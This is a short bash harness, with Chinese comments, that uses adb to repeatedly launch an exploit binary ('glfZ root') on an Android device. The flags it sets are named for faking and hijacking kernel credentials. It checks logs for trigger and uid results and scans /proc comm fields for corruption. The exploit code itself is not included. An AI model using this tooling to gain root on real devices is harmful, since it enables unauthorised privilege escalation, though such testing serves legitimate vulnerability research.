#!/bin/bash
# 每次开机连跑 N 次 comm 身份实验（可映射写值 ⇒ 不崩），每次全线程扫 comm
cd "$(dirname "$0")/../.." || exit 1
DEV=192.168.31.142:5555; LOG=tmp/root/burst_ident.log; N=${1:-4}
E=$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh | tr ' ' '\n' | grep -vE '^G12_(T2_DELAY|CREDHIJACK|OWNER_TASK|LM_WAITER|LAND_PROBE|LM_FAKE|CRED_REAL|CREDHACK|WRITE_VAL|TGT_REL|COMM_SELF_CHECK|LEAK_IN_W|LEAK_X8|LEAFZERO|GU_SAMPLE|GU_KEEP)' | tr '\n' ' ')
for r in 1 2 3 4 5; do
  for i in $(seq 1 30); do adb connect $DEV >/dev/null 2>&1
    U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
    [ -n "${U:-}" ] && [ "$U" -gt 70 ] 2>/dev/null && break; sleep 10; done
  echo "===== burst $r $(date +%H:%M:%S) uptime=$U =====" >> $LOG
  for k in $(seq 1 $N); do
    timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null; : > /data/local/tmp/gl12.log' >/dev/null 2>&1
    timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E G12_T2_DELAY=500 G12_FAKE_CRED_LOW=1 G12_TGT_REL=0x8b8 G12_LM_FAKE2=1 G12_TREE_ROOT=1 G12_TASK_FROM_CUR=1 G12_MMAP_EV=1 nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1
    for w in $(seq 1 14); do sleep 1; R=$(timeout 6 adb -s $DEV shell 'grep -ac "trig-ret" /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r'); [ "${R:-0}" != "0" ] && break; done
    M=$(timeout 12 adb -s $DEV shell 'grep -aE "fakecredlow|trig-ret|w-uid" /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
    BAD=$(timeout 30 adb -s $DEV shell 'for f in /proc/[0-9]*/comm /proc/[0-9]*/task/[0-9]*/comm; do [ -f "$f" ] || continue; c=$(cat "$f" 2>/dev/null); case "$c" in *[![:print:]]*) echo "$f:[$c]";; esac; done' 2>/dev/null|tr -d '\r'|head -3)
    echo "  [$k] $M" >> $LOG
    if [ -n "$BAD" ]; then echo "  ★★★ GARBAGE-COMM: $BAD" | tee -a $LOG; exit 0; fi
  done
  timeout 15 adb -s $DEV reboot >/dev/null 2>&1; sleep 25
done
